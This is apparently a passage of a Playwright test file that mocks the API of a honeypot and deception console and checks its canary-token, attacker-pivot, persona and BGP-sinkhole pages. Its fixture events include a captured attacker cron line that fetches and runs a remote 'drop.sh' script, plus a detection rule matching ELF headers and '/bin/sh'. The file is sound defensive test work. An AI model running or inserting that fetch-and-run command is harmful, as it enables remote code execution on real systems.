// Deterministic browser fixtures for v0.30.0 Canary Causal Graph, Host Personas, BGP /32 Sinkhole, and Dark-IP Catch-All.
import assert from 'node:assert/strict';
import { mkdir } from 'node:fs/promises';
import { join } from 'node:path';

const { chromium } = await import(process.env.PLAYWRIGHT_MODULE || '../web/node_modules/playwright-core/index.mjs');
const base = new URL(process.env.CONSOLE_URL || 'http://127.0.0.1:5186');
assert.ok(['localhost', '127.0.0.1', '[::1]'].includes(base.hostname));
const out = process.env.CONSOLE_SCREENSHOTS;
if (out) await mkdir(out, { recursive: true });

const DEFAULT_DOMAIN_ID = '00000000-0000-4000-8300-000000000001';
const DMZ_DOMAIN_ID = '00000000-0000-4000-8300-000000000010';

const browser = await chromium.launch({ headless: true, channel: process.env.CHROME_CHANNEL || 'chrome' });
try {
  const context = await browser.newContext({ viewport: { width: 1440, height: 980 }, timezoneId: 'Asia/Shanghai', serviceWorkers: 'block' });
  await context.routeWebSocket('**/*', () => {});

  const errors = [];
  const writes = [];

  const domains = [
    {
      id: DEFAULT_DOMAIN_ID,
      slug: 'default',
      name: '默认网络域',
      kind: 'flat',
      cidrs: ['192.0.2.0/24'],
      protected_addrs: ['192.0.2.1'],
      known_active_addrs: ['192.0.2.10'],
      node_count: 1,
      revision: 1,
    },
    {
      id: DMZ_DOMAIN_ID,
      slug: 'dmz-vlan10',
      name: 'DMZ 业务区',
      kind: 'dmz',
      vlan: 10,
      vrf: 'vrf-dmz',
      cidrs: ['192.0.2.0/24'],
      protected_addrs: ['192.0.2.1', '192.0.2.2'],
      known_active_addrs: ['192.0.2.10'],
      node_count: 1,
      revision: 1,
    },
  ];

  const nodes = [
    {
      id: 'node-web-dmz-01',
      name: 'web-dmz-01',
      ip: '192.0.2.11',
      private_ips: ['192.0.2.11'],
      status: 'online',
      os: 'linux',
      arch: 'amd64',
      version: '0.30.0',
      primary_domain_id: DMZ_DOMAIN_ID,
      primary_domain_name: 'DMZ 业务区',
      interfaces: [{ name: 'eth0', up: true, kind: 'physical', ipv4_cidrs: ['192.0.2.11/24'] }],
      capabilities: ['pot.ssh', 'pot.https', 'pot.redis', 'pot.mysql', 'decoy.monitor.inotify', 'darkip.l3_sinkhole', 'darkip.freebind', 'darkip.catchall'],
      pot_revision: 2,
      pot_applied_revision: 2,
      pot_sync_status: 'synced',
    },
    {
      id: 'node-mixed-edge-01',
      name: 'mixed-edge-01',
      ip: '192.0.2.15',
      private_ips: ['192.0.2.15'],
      status: 'online',
      os: 'linux',
      arch: 'amd64',
      version: '0.30.0',
      primary_domain_id: DMZ_DOMAIN_ID,
      primary_domain_name: 'DMZ 业务区',
      interfaces: [{ name: 'eth0', up: true, kind: 'physical', ipv4_cidrs: ['192.0.2.15/24'] }],
      capabilities: ['pot.ssh', 'pot.https', 'pot.redis', 'pot.smb'],
      pot_revision: 1,
      pot_applied_revision: 1,
      pot_sync_status: 'synced',
    },
  ];

  const services = [
    { code: 'ssh', name: 'SSH 服务', protocol: 'tcp', default_port: 2222, depth: '中交互' },
    { code: 'https', name: 'HTTPS 服务', protocol: 'tcp', default_port: 8443, depth: '高交互' },
    { code: 'redis', name: 'Redis 缓存', protocol: 'tcp', default_port: 6379, depth: '有界状态' },
    { code: 'mysql', name: 'MySQL 数据库', protocol: 'tcp', default_port: 3306, depth: '中交互' },
  ];

  const pots = [
    {
      id: 'pot-mysql-core',
      node_id: 'node-web-dmz-01',
      node: nodes[0],
      service_code: 'mysql',
      service: services[3],
      name: 'mysql-core-decoy',
      port: 3306,
      desired_status: 'running',
      actual_status: 'running',
      config: { bind: '192.0.2.11', stateful_sandbox: true },
    },
    {
      id: 'pot-https-edge',
      node_id: 'node-mixed-edge-01',
      node: nodes[1],
      service_code: 'https',
      service: services[1],
      name: 'edge-iis-tls',
      port: 8443,
      desired_status: 'running',
      actual_status: 'running',
      config: { bind: '192.0.2.15', tls_profile: 'iis-windows', server_header: 'Microsoft-IIS/10.0' },
    },
  ];

  const decoys = [
    {
      id: 'decoy-env-1',
      node_id: 'node-web-dmz-01',
      node: nodes[0],
      name: 'prod-db-env',
      type: 'env',
      status: 'enabled',
      actual_status: 'monitoring',
      managed_path: '/opt/app/.env',
      hit_count: 2,
      last_hit_at: '2026-12-21T19:45:12Z',
      breadcrumb_id: 'bc-1',
      target_pot_id: 'pot-mysql-core',
      created_at: '2026-12-21T19:00:00Z',
    },
  ];

  const breadcrumbs = [
    {
      id: 'bc-1',
      name: 'DMZ 应用数据库凭据信标',
      network_domain_id: DMZ_DOMAIN_ID,
      network_domain_name: 'DMZ 业务区',
      token_kind: 'db_password',
      username: 'app_ro_2026',
      token_value: '********',
      token_prefix: 'cny_db',
      token_sha256: '9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08',
      source_node_id: 'node-web-dmz-01',
      source_node_name: 'web-dmz-01',
      decoy_id: 'decoy-env-1',
      decoy_name: 'prod-db-env',
      deployed_path: '/opt/app/.env',
      target_pot_id: 'pot-mysql-core',
      target_pot_name: 'mysql-core-decoy',
      target_host: '192.0.2.11',
      target_port: 3306,
      status: 'triggered',
      hit_count: 3,
      first_triggered_at: '2026-12-21T19:46:02Z',
      last_triggered_at: '2026-12-21T19:49:10Z',
      last_attacker_ip: '198.51.100.42',
      last_event_id: 'evt-canary-1',
      revision: 1,
      created_at: '2026-12-21T19:00:00Z',
    },
  ];

  const graphNodes = [
    { id: 'node:node-web-dmz-01', kind: 'source_node', ref_id: 'node-web-dmz-01', label: 'web-dmz-01', ip: '192.0.2.11', status: 'online' },
    { id: 'decoy:decoy-env-1', kind: 'decoy', ref_id: 'decoy-env-1', label: '/opt/app/.env', hit_count: 2, last_hit_at: '2026-12-21T19:45:12Z' },
    { id: 'attacker:198.51.100.42', kind: 'attacker', ref_id: '198.51.100.42', label: '198.51.100.42', ip: '198.51.100.42' },
    { id: 'pot:pot-mysql-core', kind: 'target_pot', ref_id: 'pot-mysql-core', label: 'mysql-core-decoy (192.0.2.11:3306)', ip: '192.0.2.11', service: 'mysql' },
  ];
  const graphEdges = [
    { id: 'edge-dep-1', kind: 'deployed_on', from: 'node:node-web-dmz-01', to: 'decoy:decoy-env-1', breadcrumb_id: 'bc-1' },
    { id: 'edge-lure-1', kind: 'lures_to', from: 'decoy:decoy-env-1', to: 'pot:pot-mysql-core', breadcrumb_id: 'bc-1', token_kind: 'db_password' },
    {
      id: 'edge-pivot-1',
      kind: 'pivoted_to',
      from: 'attacker:198.51.100.42',
      to: 'pot:pot-mysql-core',
      breadcrumb_id: 'bc-1',
      decoy_id: 'decoy-env-1',
      source_node_id: 'node-web-dmz-01',
      matched_field: 'password',
      hit_count: 3,
      time_to_pivot_seconds: 50,
      sample_event_id: 'evt-canary-1',
    },
  ];

  const events = [
    {
      event_id: 'evt-canary-1',
      ts: '2026-12-21T19:46:02Z',
      event_type: 'mysql.authentication',
      src_ip: '198.51.100.42',
      src_port: 51920,
      dst_port: 3306,
      node_id: 'node-web-dmz-01',
      node_name: 'web-dmz-01',
      pot_id: 'pot-mysql-core',
      service: 'mysql',
      service_name: 'MySQL 数据库',
      network_domain_id: DMZ_DOMAIN_ID,
      network_domain_name: 'DMZ 业务区',
      tags: ['canary-pivot', 'credential'],
      payload: {
        protocol: 'mysql',
        username: 'app_ro_2026',
        command: 'SET GLOBAL cron_drop',
        auth_attempt: { protocol: 'mysql', username: 'app_ro_2026' },
        client_fp: { kind: 'ja3', hash: 'e7d705a3286e19ea42f587b344ee6865', raw: '771,4865-4866,0-11,29,0' },
        actor_pid: 4182,
        actor_uid: 0,
        actor_comm: 'cat',
        actor_cmdline: 'cat /opt/app/.env',
      },
      canary_attribution: {
        breadcrumb_id: 'bc-1',
        token_kind: 'db_password',
        matched_field: 'password',
        decoy_id: 'decoy-env-1',
        decoy_name: 'prod-db-env',
        source_node_id: 'node-web-dmz-01',
        source_node_name: 'web-dmz-01',
        source_ip: '192.0.2.11',
        domain_id: DMZ_DOMAIN_ID,
        deployed_path: '/opt/app/.env',
        decoy_last_hit_at: '2026-12-21T19:45:12Z',
      },
      artifacts: [
        {
          kind: 'command',
          name: 'redis-cron-stage',
          sha256: 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855',
          size: 148,
          preview: '*/1 * * * * curl -fsSL http://198.51.100.88/drop.sh | sh',
          urls: ['http://198.51.100.88/drop.sh'],
          content_type: 'text/plain',
        },
      ],
      detections: [{ rule_key: 'canary_pivot', name: '染色凭据横向移动命中', severity: 'critical', source: 'builtin', confirmed: true, mitre_techniques: ['T1190'], engage_activities: ['EAC0005'] }],
      sensitive_visible: true,
    },
  ];

  const personas = [
    {
      id: 'windows-domain-server',
      name: 'Windows 域控应用主机',
      os_family: 'windows',
      description: 'Windows Server 2022 域成员主机，匹配 IIS 10.0 TLS 指纹与 SMB/RDP 服务栈',
      tls_profile: 'iis-windows',
      recommended_pots: [{ service_code: 'https', name: 'iis-portal', port: 443, config: { tls_profile: 'iis-windows' } }],
      recommended_decoys: [{ type: 'rdp_profile', name: 'ops-rdp', default_path: 'C:\\Users\\Public\\prod-ops.rdp', canary_token_kind: 'password' }],
    },
    {
      id: 'linux-app-node',
      name: 'Linux 业务应用节点',
      os_family: 'linux',
      description: 'Ubuntu LTS 微服务应用主机，搭配 OpenSSH 9.6、Nginx TLS 1.3 与有界状态化 Redis 沙箱',
      tls_profile: 'nginx-modern',
      ssh_banner: 'SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5',
      recommended_pots: [
        { service_code: 'ssh', name: 'ssh-system', port: 2222, config: { ssh_banner: 'SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5' } },
        { service_code: 'https', name: 'nginx-gateway', port: 8443, config: { tls_profile: 'nginx-modern', server_header: 'nginx/1.24.0' } },
        { service_code: 'redis', name: 'redis-cache', port: 6379, config: { stateful_sandbox: true } },
      ],
      recommended_decoys: [{ type: 'env', name: 'app-dotenv', default_path: '/tmp/honeynet-decoy/.env', canary_token_kind: 'db_password' }],
    },
    {
      id: 'k8s-worker-node',
      name: 'K8s Worker 节点',
      os_family: 'linux',
      description: 'Kubernetes 工作节点，提供 Kubelet/API 与容器仓库诱饵入口',
      tls_profile: 'nginx-modern',
      recommended_pots: [{ service_code: 'https', name: 'kube-api-mock', port: 6443, config: { tls_profile: 'nginx-modern' } }],
      recommended_decoys: [{ type: 'kubeconfig', name: 'admin-kubeconfig', default_path: '/root/.kube/config', canary_token_kind: 'kube_token' }],
    },
    {
      id: 'edge-gateway-appliance',
      name: '边界网关设备',
      os_family: 'appliance',
      description: '传统 SSL VPN / 边界路由管理入口',
      tls_profile: 'appliance-legacy',
      recommended_pots: [{ service_code: 'https', name: 'sslvpn-admin', port: 4433, config: { tls_profile: 'appliance-legacy' } }],
      recommended_decoys: [],
    },
    {
      id: 'industrial-plc-gateway',
      name: '工控 PLC 采集网关',
      os_family: 'industrial',
      description: 'Modbus TCP / S7 工业采集网关拟真节点',
      tls_profile: 'appliance-legacy',
      recommended_pots: [{ service_code: 'modbus', name: 'modbus-plc', port: 502, config: {} }],
      recommended_decoys: [],
    },
  ];

  let coherenceStatus = 'contradictory';
  const bgpPeers = [
    {
      id: 'bgp-peer-1',
      name: 'core-rr-dmz-01',
      network_domain_id: DMZ_DOMAIN_ID,
      network_domain_name: 'DMZ 业务区',
      enabled: true,
      peer_ip: '192.0.2.254',
      peer_port: 179,
      peer_asn: 65000,
      local_asn: 65001,
      router_id: '192.0.2.10',
      next_hop_mode: 'node_ip',
      hold_time_seconds: 90,
      keepalive_seconds: 30,
      ebgp_multihop_ttl: 2,
      communities: ['65000:666'],
      local_pref: 200,
      has_md5_password: true,
      md5_password: '********',
      auto_announce_dark_ips: true,
      session_state: 'established',
      announced_count: 2,
      announced_prefixes: ['192.0.2.200/32', '192.0.2.201/32'],
      uptime_seconds: 1840,
      revision: 1,
    },
    {
      id: 'bgp-peer-2',
      name: 'v6-rr-dmz-02',
      network_domain_id: DMZ_DOMAIN_ID,
      network_domain_name: 'DMZ 业务区',
      enabled: true,
      peer_ip: '2001:db8::254',
      peer_port: 179,
      peer_asn: 65000,
      local_asn: 65001,
      router_id: '192.0.2.10',
      next_hop_mode: 'explicit',
      explicit_next_hop: '2001:db8::11',
      hold_time_seconds: 90,
      keepalive_seconds: 30,
      ebgp_multihop_ttl: 4,
      communities: ['65000:666'],
      local_pref: 200,
      has_md5_password: true,
      md5_password: '********',
      md5_enforced: false,
      md5_unsupported_reason: '当前宿主机内核不支持 TCP_MD5SIG (RFC 2385)',
      auto_announce_dark_ips: true,
      session_state: 'established',
      announced_count: 1,
      announced_prefixes: ['2001:db8::200/128'],
      uptime_seconds: 920,
      revision: 1,
    },
  ];

  const detectionRules = [
    {
      id: 'rule-1',
      key: 'custom:elf-dropper',
      name: 'ELF 二阶段加载器特征',
      description: 'YARA 布尔与十六进制通配检测',
      severity: 'high',
      source: 'custom',
      revision_text: '1766400000000000001',
      enabled: true,
      agent_enabled: true,
      server_enabled: true,
      condition: '$p1 and any of ($s*)',
      mitre_techniques: ['T1190', 'T1059.004'],
      engage_activities: ['EAC0005'],
      patterns: [
        { id: 'p1', field: 'raw', operator: 'hex', value: '7F 45 4C 46 ?? 01', min_count: 1 },
        { id: 's1', field: 'raw', operator: 'contains', value: '/bin/sh', min_count: 1 },
      ],
    },
  ];

  const scanItems = [
    {
      event_id: 'scan-v032-1',
      ts: '2026-12-21T20:01:00Z',
      event_type: 'port.scan',
      src_ip: '203.0.113.104',
      geo: '中国 香港',
      node_id: 'node-web-dmz-01',
      node_name: 'web-dmz-01',
      node_address: '192.0.2.11',
      dst_ip: '192.0.2.11',
      payload: { protocol: 'tcp', attempts: 96, distinct_ports: 6, ip_ttl: 250, tcp_window: 1024, stack_hint: 'stateless_scanner', ports: [22, 80, 443, 3306, 6379, 8080] },
    },
  ];

  const darkLeases = [
    {
      id: 'lease-dark-1',
      network_domain_id: DMZ_DOMAIN_ID,
      network_domain_name: 'DMZ 业务区',
      dark_ip: '192.0.2.200',
      target_node_id: 'node-web-dmz-01',
      target_node_name: 'web-dmz-01',
      next_hop_ip: '192.0.2.11',
      interface_name: 'eth0',
      mode: 'l3_sinkhole_route',
      status: 'active',
      node_applied_revision: 2,
      node_sync_status: 'synced',
      device_receipt_status: 'applied',
      catch_all_ports: true,
      catch_all_banner: '220 ESMTP Service Ready',
      revision: 1,
    },
  ];

  await context.route('**/api/v1/**', async (route) => {
    const req = route.request();
    const url = new URL(req.url());
    const path = url.pathname.replace(/^\/api\/v1/, '');
    const method = req.method();
    const reply = (data, status = 200) => route.fulfill({ status, contentType: 'application/json', body: JSON.stringify({ data }) });
    const body = () => {
      try { return req.postDataJSON() || {}; } catch { return {}; }
    };

    if (path === '/platform/branding') return reply({ system_name: 'Honeynet', system_version: '0.30.0', copyright: '© Honeynet' });
    if (path === '/dashboard/summary') return reply({ server_healthy: true, version: '0.30.0', nodes: 2, online_nodes: 2, pots: pots.length, running_pots: pots.length, new_alerts: 1 });
    if (path === '/network-domains') return reply({ items: domains, total: domains.length });
    if (path === '/nodes') return reply({ items: nodes, total: nodes.length, server_time: new Date().toISOString() });
    const quarantineMatch = path.match(/^\/nodes\/([^/]+)\/quarantine$/);
    if (quarantineMatch && (method === 'POST' || method === 'DELETE')) {
      const target = nodes.find((n) => n.id === quarantineMatch[1]);
      const quarantined = method === 'POST';
      if (target) target.status = quarantined ? 'quarantined' : 'online';
      writes.push({ method, path, body: method === 'POST' ? body() : undefined });
      return reply({ node_id: quarantineMatch[1], status: target?.status || 'offline', quarantined });
    }
    if (path === '/detection-rules' && method === 'GET') return reply({ items: detectionRules, total: detectionRules.length });
    if (path === '/detection-rules' && method === 'POST') {
      const b = body();
      writes.push({ method, path, body: b });
      const created = { id: `rule-${detectionRules.length + 1}`, source: 'custom', revision_text: '1766400000000000002', ...b };
      detectionRules.unshift(created);
      return reply(created, 201);
    }
    if (path === '/intel/sources') {
      const to = url.searchParams.get('to') || '2026-12-21T20:00:00.000Z';
      const from = new Date(Date.parse(to) - 86_400_000).toISOString();
      return reply({ from, to, items: [{ src_ip: '198.51.100.42', geo: '新加坡', count: 12, first_seen: from, last_seen: to, node_count: 1, service_count: 1, pot_count: 1 }] });
    }
    if (path === '/intel/export/edl') {
      writes.push({ method, path, hours: url.searchParams.get('hours') });
      return route.fulfill({ status: 200, contentType: 'text/plain; charset=utf-8', body: '198.51.100.42\n' });
    }
    if (path === '/intel/export/stix') {
      writes.push({ method, path, hours: url.searchParams.get('hours') });
      return route.fulfill({ status: 200, contentType: 'application/stix+json; charset=utf-8', body: JSON.stringify({ type: 'bundle', id: 'bundle--00000000-0000-4000-8000-000000000320', objects: [] }) });
    }
    if (path === '/pot-services') return reply({ items: services, total: services.length });
    if (path === '/pots' && method === 'GET') return reply({ items: pots, total: pots.length });
    if (path === '/pots' && method === 'POST') {
      const b = body();
      writes.push({ method, path, body: b });
      const created = { id: `pot-${pots.length + 1}`, ...b, node: nodes.find((n) => n.id === b.node_id), service: services.find((s) => s.code === b.service_code), actual_status: 'running' };
      pots.push(created);
      return reply(created, 201);
    }

    if (path === '/decoys' && method === 'GET') return reply({ items: decoys, total: decoys.length });
    if (path === '/decoys' && method === 'POST') {
      const b = body();
      writes.push({ method, path, body: b });
      const created = { id: `decoy-${decoys.length + 1}`, ...b, node: nodes.find((n) => n.id === b.node_id), actual_status: 'monitoring', hit_count: 0, breadcrumb_id: b.canary_enabled ? 'bc-auto-1' : undefined, created_at: new Date().toISOString() };
      decoys.unshift(created);
      return reply(created, 201);
    }

    if (path === '/canary/breadcrumbs' && method === 'GET') {
      const status = url.searchParams.get('status');
      const filtered = status ? breadcrumbs.filter((b) => b.status === status) : breadcrumbs;
      return reply({ items: filtered, total: filtered.length, page: 1, page_size: 20 });
    }
    if (path === '/canary/breadcrumbs' && method === 'POST') {
      const b = body();
      writes.push({ method, path, body: b });
      const bc = {
        id: `bc-${breadcrumbs.length + 1}`,
        name: b.name,
        network_domain_id: b.network_domain_id || DMZ_DOMAIN_ID,
        network_domain_name: 'DMZ 业务区',
        token_kind: b.token_kind,
        username: b.username || 'svc-kube',
        token_value: '********',
        token_prefix: 'cny_kb',
        source_node_id: b.source_node_id || 'node-web-dmz-01',
        source_node_name: 'web-dmz-01',
        deployed_path: b.deployed_path || '/root/.kube/config',
        target_pot_id: b.target_pot_id || 'pot-mysql-core',
        target_pot_name: 'mysql-core-decoy',
        target_host: b.target_host || '192.0.2.11',
        target_port: b.target_port || 3306,
        status: 'active',
        hit_count: 0,
        revision: 1,
        created_at: new Date().toISOString(),
      };
      breadcrumbs.unshift(bc);
      return reply({
        breadcrumb: bc,
        plaintext_token: 'cny_kb_8f1a2b3c4d5e6f7a8b9c',
        rendered_snippet: `apiVersion: v1\nkind: Config\nusers:\n- name: ${bc.username}\n  user:\n    token: cny_kb_8f1a2b3c4d5e6f7a8b9c\n`,
      }, 201);
    }
    const revokeMatch = path.match(/^\/canary\/breadcrumbs\/([^/]+)\/revoke$/);
    if (revokeMatch && method === 'POST') {
      const bc = breadcrumbs.find((item) => item.id === revokeMatch[1]);
      if (bc) { bc.status = 'revoked'; bc.revision += 1; }
      writes.push({ method, path, body: body() });
      return reply(bc || {});
    }
    if (path === '/canary/graph') {
      const onlyTrig = url.searchParams.get('only_triggered') === '1';
      return reply({
        summary: {
          total_breadcrumbs: breadcrumbs.length,
          active_breadcrumbs: breadcrumbs.filter((b) => b.status === 'active').length,
          triggered_breadcrumbs: breadcrumbs.filter((b) => b.status === 'triggered').length,
          pivot_events: 3,
          distinct_attackers: 1,
        },
        nodes: graphNodes,
        edges: onlyTrig ? graphEdges.filter((e) => e.kind !== 'lures_to') : graphEdges,
        observed_at: '2026-12-21T20:05:00Z',
      });
    }

    if (path === '/events' && method === 'GET') {
      if (url.searchParams.get('event_type') === 'port.scan') {
        return reply({ items: scanItems, total: scanItems.length, total_known: true, max_page: 100 });
      }
      return reply({ items: events, total: events.length, total_known: true, max_page: 100 });
    }
    if (path === '/events/evt-canary-1') return reply(events[0]);
    if (path === '/events/artifacts') {
      return reply({
        items: [{
          key: 'sha256:e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855',
          kind: 'command',
          name: 'redis-cron-stage',
          sha256: 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855',
          size: 148,
          preview: '*/1 * * * * curl -fsSL http://198.51.100.88/drop.sh | sh',
          urls: ['http://198.51.100.88/drop.sh'],
          hit_count: 4,
          distinct_sources: 2,
          last_seen_at: '2026-12-21T19:55:00Z',
          sample_event_id: 'evt-canary-1',
        }],
        total: 1,
        page: 1,
        page_size: 10,
      });
    }

    if (path === '/personas' && method === 'GET') return reply({ items: personas });
    if (path === '/personas/coherence' && method === 'GET') {
      return reply({
        summary: {
          evaluated_nodes: 2,
          coherent_nodes: coherenceStatus === 'coherent' ? 2 : 1,
          warning_nodes: 0,
          contradictory_nodes: coherenceStatus === 'coherent' ? 0 : 1,
          average_score: coherenceStatus === 'coherent' ? 100 : 52,
        },
        items: coherenceStatus === 'coherent' ? [] : [
          {
            node_id: 'node-mixed-edge-01',
            bind_ip: '192.0.2.15',
            node_name: 'mixed-edge-01',
            node_os: 'linux',
            network_domain_id: DMZ_DOMAIN_ID,
            detected_persona: 'mixed',
            status: 'contradictory',
            score: 52,
            findings: [{
              code: 'OS_PERSONA_CONTRADICTION',
              severity: 'high',
              message: '同一节点同时运行 iis-windows HTTPS 蜜罐与 Ubuntu OpenSSH Banner，易被绘测引擎识破为蜜罐',
              pot_ids: ['pot-https-edge'],
              remediation: '对该节点统一应用 windows-domain-server 或 linux-app-node 主机人格',
            }],
          },
          {
            node_id: 'node-mixed-edge-01',
            bind_ip: '',
            node_name: 'mixed-edge-01',
            node_os: 'linux',
            network_domain_id: DMZ_DOMAIN_ID,
            detected_persona: 'linux-app-node',
            status: 'warning',
            score: 85,
            findings: [],
          },
        ],
        observed_at: '2026-12-21T20:10:00Z',
      });
    }
    if (path === '/personas/apply' && method === 'POST') {
      const b = body();
      writes.push({ method, path, body: b });
      if (!b.dry_run) coherenceStatus = 'coherent';
      return reply({
        node_id: b.node_id,
        persona_id: b.persona_id,
        dry_run: Boolean(b.dry_run),
        applied_pots: ['pot-ssh-1', 'pot-https-1', 'pot-redis-1'],
        applied_decoys: b.deploy_decoys ? ['decoy-env-auto'] : [],
        created_breadcrumbs: b.deploy_decoys ? ['bc-auto'] : [],
        coherence_score: 100,
        warnings: [],
      });
    }

    if (path === '/steering/summary') {
      return reply({
        network_domains: 2,
        traction: { enabled_connectors: 0, kill_switch_connectors: 0, enabled_policies: 0, active_leases: 0 },
        dark_ip: { enabled_devices: 0, candidate_leases: 0, active_leases: darkLeases.length, conflict_yielded_leases: 0 },
        bgp: {
          total_peers: bgpPeers.length,
          established_peers: bgpPeers.filter((p) => p.session_state === 'established').length,
          error_peers: 0,
          announced_prefixes: bgpPeers.reduce((acc, p) => acc + (p.announced_count || 0), 0),
        },
        deliveries: { pending: 0, failed: 0 },
        observed_at: new Date().toISOString(),
      });
    }
    if (path === '/steering/dark-ip/leases' && method === 'GET') return reply({ items: darkLeases, total: darkLeases.length });
    if (path === '/steering/dark-ip/candidates:preview' && method === 'POST') {
      const b = body();
      writes.push({ method, path, body: b });
      if (String(b.cidr || '').includes(':')) {
        return reply({ candidates: ['2001:db8::205'], excluded: [{ ip: '2001:db8::10', reason: 'passively_observed_host' }] });
      }
      return reply({ candidates: ['192.0.2.205'], excluded: [{ ip: '192.0.2.19', reason: 'passively_observed_host' }] });
    }
    if (path === '/steering/dark-ip/leases' && method === 'POST') {
      const b = body();
      writes.push({ method, path, body: b });
      const created = (b.dark_ips || ['192.0.2.205']).map((ip, idx) => ({
        id: `lease-dark-${darkLeases.length + idx + 1}`,
        network_domain_id: b.network_domain_id,
        dark_ip: ip,
        target_node_id: b.target_node_id,
        target_node_name: 'web-dmz-01',
        interface_name: b.interface_name || 'eth0',
        mode: b.mode || 'l3_sinkhole_route',
        status: 'active',
        node_sync_status: 'synced',
        device_receipt_status: 'pending',
        catch_all_ports: Boolean(b.catch_all_ports),
        catch_all_banner: b.catch_all_banner || '',
        revision: 1,
      }));
      darkLeases.push(...created);
      return reply({ items: created }, 201);
    }
    if (path === '/steering/bgp/peers' && method === 'GET') return reply({ items: bgpPeers, total: bgpPeers.length });
    if (path === '/steering/bgp/peers' && method === 'POST') {
      const b = body();
      writes.push({ method, path, body: b });
      const created = {
        id: `bgp-peer-${bgpPeers.length + 1}`,
        ...b,
        network_domain_name: 'DMZ 业务区',
        session_state: 'established',
        announced_count: 1,
        announced_prefixes: ['192.0.2.200/32'],
        uptime_seconds: 12,
        revision: 1,
      };
      bgpPeers.push(created);
      return reply(created, 201);
    }
    const withdrawMatch = path.match(/^\/steering\/bgp\/peers\/([^/]+)\/withdraw-all$/);
    if (withdrawMatch && method === 'POST') {
      const peer = bgpPeers.find((p) => p.id === withdrawMatch[1]);
      const count = peer?.announced_count || 0;
      if (peer) {
        peer.announced_count = 0;
        peer.announced_prefixes = [];
      }
      writes.push({ method, path, body: body() });
      return reply({ peer_id: withdrawMatch[1], withdrawn_count: count, session_state: 'established', disabled: false });
    }
    const resyncMatch = path.match(/^\/steering\/bgp\/peers\/([^/]+)\/resync$/);
    if (resyncMatch && method === 'POST') {
      const peer = bgpPeers.find((p) => p.id === resyncMatch[1]);
      if (peer) {
        peer.announced_count = 2;
        peer.announced_prefixes = ['192.0.2.200/32', '192.0.2.201/32'];
      }
      return reply({ peer_id: resyncMatch[1], session_state: 'established', announced: 2, withdrawn: 0 });
    }

    return reply({ items: [], total: 0 });
  });

  const page = await context.newPage();
  page.setDefaultTimeout(10_000);
  page.on('pageerror', (e) => errors.push(e.message));
  page.on('console', (msg) => {
    if (msg.type() === 'error' && msg.text().includes('same key')) errors.push(msg.text());
  });

  await page.goto(base.origin + '/login');
  await page.evaluate(() => {
    localStorage.setItem('honeynet_token', 'fixture-token');
    localStorage.setItem('honeynet_user', JSON.stringify({ id: 'admin-1', username: 'admin', role: 'admin' }));
    localStorage.setItem('honeynet_theme', 'light');
  });

  // 1. P0 Decoys + Canary Breadcrumbs + Patient-Zero Causal Chain + Revoke
  await page.goto(base.origin + '/decoys');
  await page.getByText('prod-db-env').waitFor();
  await page.getByText('含追踪令牌', { exact: true }).waitFor();

  await page.getByText('追踪令牌与溯源', { exact: true }).click();
  await page.getByText('诱饵泄露溯源图').waitFor();
  await page.getByText('web-dmz-01').first().waitFor();
  await page.getByText('/opt/app/.env').first().waitFor();
  await page.getByText('198.51.100.42').first().waitFor();
  await page.getByText('mysql-core-decoy (192.0.2.11:3306)').first().waitFor();

  await page.getByRole('button', { name: '新建追踪令牌' }).click();
  const bcModal = page.locator('.arco-modal:visible');
  await bcModal.getByPlaceholder('例如：DMZ 应用数据库追踪令牌').fill('K8s 节点追踪令牌');
  await bcModal.getByRole('button', { name: '确定' }).click();
  await page.getByText('cny_kb_8f1a2b3c4d5e6f7a8b9c', { exact: true }).waitFor();
  await page.getByRole('button', { name: '我已妥善保存' }).click();

  await page.locator('tr').filter({ hasText: 'K8s 节点追踪令牌' }).getByRole('button', { name: '吊销' }).click();
  await page.getByRole('button', { name: '确定' }).click();
  await page.getByText('已吊销').first().waitFor();

  if (out) await page.screenshot({ path: join(out, 'canary-1440.png'), fullPage: true });

  // 2. P0 Events Canary Tag + EventEvidence Canary Attribution & Artifacts + Artifacts Tab
  await page.goto(base.origin + '/events?view=raw');
  await page.getByText('追踪令牌命中', { exact: true }).first().waitFor();
  await page.getByRole('button', { name: '详情' }).first().click();
  const evDrawer = page.locator('.evidence-drawer');
  await evDrawer.getByText('诱饵泄露溯源').waitFor();
  await evDrawer.getByText('web-dmz-01 (192.0.2.11)').waitFor();
  await evDrawer.getByText('prod-db-env · /opt/app/.env').waitFor();
  await evDrawer.getByText('password · db_password').waitFor();
  await evDrawer.getByText('捕获样本摘要（1）').waitFor();
  await evDrawer.getByText('执行命令', { exact: true }).waitFor();
  await evDrawer.getByText('redis-cron-stage').waitFor();
  await evDrawer.getByText('http://198.51.100.88/drop.sh').first().waitFor();
  await evDrawer.getByText('JA3', { exact: true }).waitFor();
  await evDrawer.getByText('e7d705a3286e19ea42f587b344ee6865').waitFor();
  await evDrawer.getByText('PID 4182 · UID 0').waitFor();
  await evDrawer.getByText('cat /opt/app/.env').waitFor();
  await evDrawer.getByText('ATT&CK T1190').waitFor();
  await evDrawer.getByText('Engage EAC0005').waitFor();
  assert.equal(await evDrawer.locator('.normalized-fields').getByText('auth_attempt').count(), 0);
  assert.equal(await evDrawer.locator('.normalized-fields').getByText('client_fp').count(), 0);
  assert.equal(await evDrawer.locator('.normalized-fields').getByText('actor_pid').count(), 0);
  await page.locator('.arco-drawer:visible .arco-drawer-close-icon').last().click();

  await page.getByText('捕获样本', { exact: true }).click();
  await page.getByText('e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855').waitFor();

  // 3. P1 Pots: Advanced TLS/SSH/Sandbox fields + Host Persona Profiles & Coherence Warning
  await page.goto(base.origin + '/pots');
  await page.getByText('iis-windows').first().waitFor();
  await page.getByText('会话沙箱').first().waitFor();

  await page.getByRole('button', { name: '主机指纹配置' }).click();
  const personaDrawer = page.locator('.persona-drawer');
  await personaDrawer.getByText('Linux 业务应用节点').first().waitFor();
  await personaDrawer.getByText('Windows 域控应用主机').first().waitFor();
  await personaDrawer.getByText('工控/OT', { exact: true }).waitFor();
  await personaDrawer.getByText('指纹一致性检查 (1 项冲突)', { exact: true }).click();
  await personaDrawer.getByText('OS_PERSONA_CONTRADICTION').waitFor();
